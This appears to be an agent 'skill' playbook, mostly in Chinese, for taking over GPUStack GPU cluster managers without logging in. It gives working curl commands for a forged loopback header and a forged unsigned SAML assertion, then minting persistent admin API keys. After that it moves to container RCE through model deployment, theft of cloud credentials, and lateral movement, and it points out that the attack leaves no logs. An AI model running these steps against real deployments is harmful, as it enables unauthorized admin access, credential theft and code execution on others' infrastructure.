---
name: gpustack-preauth-admin-takeover
aliases: ["算力平台没登录就接管超管", "GPU管理平台预认证打超管", "没账号也能进GPU管理台"]
description: Use when 目标是 GPUStack：两条预认证链直接接管 admin。
category: security
tags: "gpustack,gpu集群,ai基础设施,认证绕过,loopback,saml,预认证,CVE-2026-102895,CVE-2026-102894,api key,模型部署"
metadata:
  tags: "gpustack,gpu集群,ai基础设施,认证绕过,loopback,saml,预认证"
  category: "security"
---

# GPUStack 预认证管理员接管 — two bugs, one admin

GPUStack（开源 GPU 集群管理器，跑推理模型）2.1.x 上存在两条互不依赖的预认证链路，都能直接落到内置 admin：
`CVE-2026-102895`（trusted-loopback 提权）+ `CVE-2026-102894`（未验签 SAML 回调）。
前者 2.2.0 修，后者 2.2.2 修；**只升到 2.2.0 仍会被 SAML 链打穿**。CVSS 9.8 / 9.1，前者已进 CISA KEV（2026-11-09），厂商记录在野利用（攻击者建 inference backend 跑反弹 shell）。

## 1. 指纹与版本边界

```bash
# 入口：默认 embedded gateway 80，API 常 loopback 绑 30080；关网关形态常见 nginx 反代
curl -s -o /dev/null -w "%{http_code}\n" http://T:PORT/v2/users
curl -s http://T:PORT/auth/config            # 200 且 {} = SAML 未配置（仍然是洞）
curl -s http://T:PORT/v2/models -o /dev/null -w "%{http_code}\n"
```

标志物：`gpustack_session` cookie、API Key 前缀 `gpustack_`、`/v2/` 前缀（2.1.x）、`/v2/gpu-devices`、`/v2/workers`、`/v2/cloud-credentials`。

版本边界（带 git，别只记版本号）：

| 版本 | 结果 | git |
|---|---|---|
| 2.1.2 | 两条都通 | `435deed` |
| 2.2.0 | loopback 修（要网关 token 才信头），SAML 仍通 | `c6e6b91` |
| 2.2.2 | 两条都修（走 `process_response()` + provider 门） | `6bc353b` |

`--force-auth-localhost` 只关 loopback 链（2.2.0 之前可作临时缓解），**对 SAML 链零作用**。

## 2. 链 A — trusted-loopback → admin（CVE-2026-102895）

源码逻辑（2.1.2 `gpustack/api/auth.py`）：无凭据时，来源 IP 等于 `127.0.0.1` 且 `force_auth_localhost=false`（默认）→ 直接取第一个 `is_admin` 用户。来源 IP 的取法二选一：

```python
def client_ip_getter(request):
    if request.app.state.server_config.gateway_mode == GatewayModeEnum.embedded:
        return request.headers.get("X-GPUStack-Real-IP", "")   # 客户端可控
    return request.client.host                                  # 反代场景=代理的 loopback
```

三种打法，按现场选：

```bash
# A1 header 伪造（默认 embedded gateway 形态）
curl -i -H 'X-GPUStack-Real-IP: 127.0.0.1' http://T:PORT/v2/users
# 对照：同请求不带头 → 401 {"code":401,"reason":"Scoped",...}

# A2 同机反代（--gateway-mode disabled + nginx proxy_pass http://127.0.0.1:30080）
curl -i http://T:PORT/v2/users        # 每个远程访问者在 API 看来都是 127.0.0.1

# A3 直连 loopback（已在主机上，或打 embedded gateway 的 loopback API 端口）
curl -i http://127.0.0.1:30080/v2/users
```

命中回显：`{"items":[{"username":"admin","is_admin":true,...}],"pagination":{"total":N,...}}`。

持久化（关键：API Key 校验不看来源 IP，拿到后从任何地址都是 admin）：

```bash
curl -s -X POST http://T:PORT/v2/api-keys \
  -H 'Content-Type: application/json' -H 'X-GPUStack-Real-IP: 127.0.0.1' \
  -d '{"name":"poc"}' | tee /tmp/gk.json
# 取 value（gpustack_...）后换任意来源重放
curl -s -H "Authorization: Bearer gpustack_xxx" http://T:PORT/v2/users
```

## 3. 链 B — 未验签 SAML 回调 → admin（CVE-2026-102894）

回调把 `SAMLResponse` base64 解出、lxml 解析、读 `.//NameID`，然后查/建用户并签 JWT —— **全程不调 `OneLogin_Saml2_Auth.process_response()`**，所以签名/issuer/audience/destination/时间条件一个都不校验，SAML 没配置也照收。`NameID=admin` 直接是管理员会话；`NameID=任意新名` 会 provision 一个普通用户。

```bash
# 1) 前置：确认 provider 状态（{} 就是没配，照样能打）
curl -s http://T:PORT/auth/config

# 2) 造最小未签名断言
cat > /tmp/saml.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
    ID="_poc" Version="2.0" IssueInstant="2026-01-01T00:00:00Z">
  <saml:Issuer>https://attacker.invalid/saml-idp</saml:Issuer>
  <samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>
  <saml:Assertion ID="_assertion" Version="2.0" IssueInstant="2026-01-01T00:00:00Z">
    <saml:Subject><saml:NameID>admin</saml:NameID></saml:Subject>
  </saml:Assertion>
</samlp:Response>
XML

SAML=$(base64 -w0 /tmp/saml.xml)
curl -i -X POST http://T:PORT/auth/saml/callback \
  --data-urlencode "SAMLResponse=$SAML"
# 期望：HTTP 303 + Set-Cookie: gpustack_session=<JWT>
```

拿 cookie 读 admin 名单 + 铸持久 key：

```bash
curl -s -H "Cookie: gpustack_session=<JWT>" http://T:PORT/v2/users
curl -s -X POST http://T:PORT/v2/api-keys -H 'Content-Type: application/json' \
  -H "Cookie: gpustack_session=<JWT>" -d '{"name":"poc"}'
```

修复后的对照回显：2.2.2 在解析前就被 provider 门挡掉 → `400 {"code":400,"reason":"BadRequest","message":"SAML is not configured"}`；2.2.0 仍然签发会话（所以 SAML 边界是 2.2.2 不是 2.2.0）。

## 4. 拿 admin 之后

- `POST /v2/models` / inference backend：GPUStack 的"模型部署"就是拉镜像/跑命令 → **容器 RCE**（本库 `venom-root` 的 `t_gpustack` 通道即是这条；拿到 admin 等于拿到部署权，比未授权模型接口更稳）
- `GET /v2/cloud-credentials`、`/v2/workers`、`/v2/api-keys`：云凭据、全部节点、全部 key
- 节点横移：worker 上的 docker/k8s（GPUStack 常与 Docker API 2375、Ray、Jupyter 同宿主，见 `venom-root`）

## 5. 判据（必须带对照组，不然是假阳性）

1. 基线：同一请求**不带** `X-GPUStack-Real-IP` → 401；带 → 200 admin 名单，差异只有一个头。
2. 反代链：直接打 API（非 loopback 来源）401；打反代 200。
3. 负控：`--source-ip 127.0.0.2`（仍是 loopback 段但不是 `127.0.0.1`）→ 401。
4. 修复对照：2.2.0 三条 loopback 全 401；2.2.2 SAML 回 400。
5. 成功利用**不写应用日志**（`evidence/08`：callback 只记异常、uvicorn access log 关闭、loopback 提权静默），别拿"日志干净"当没打成功。

## 6. Pitfalls

- 2.1.x 前缀是 `/v2`。网上老扫描器打 `/v1/*` 一个都打不中，别据此判"无洞"。
- header 链只在 `gateway_mode=embedded` 成立；`disabled` 形态走 TCP peer，需要同机反代。
- `force_auth_localhost=true` 只封 loopback，SAML 回调照样签发。
- 2.2.0 之后头必须由带网关 token 的网关转发才被信；别再拿 header 打 2.2.x 说洞还在。
- CVE 号易混：`102895`=loopback，`102894`=SAML。

## 7. 复现件

```bash
# PoC（stdlib，两种模式）
python3 poc.py --mode loopback --via header --base-url http://T:PORT
python3 poc.py --mode loopback --via proxy  --base-url http://T:PORT --api-url http://T:30080 --source-ip 127.0.0.2
python3 poc.py --mode saml --base-url http://T:PORT --user admin
# 本地五实例 lab（官方镜像 + nginx）
docker compose up -d
```

归档：`/root/absorb/CVE-2026-102895-POC/repo`（README 全文 / `poc.py` / `evidence/00-08` / `nginx/proxy.conf` / `setup/lab-driver.py`）
证据要点：`evidence/01` loopback-proxy、`02` direct+source 负控、`03` forged header、`04` 2.2.0 对照、`05` SAML 接管、`06` 2.2.2 对照、`07` force-auth 缓解、`08` 无日志。

## 关联

- 容器侧后利用：`venom-root`（GPUStack 恶意模型 → 容器 RCE 通道）
- AI 基础设施面：`ai-infrastructure-attack`、`monitoring-plane-unauth-recon`
- 同类"来源信任"错配：`trusted-ip-header`
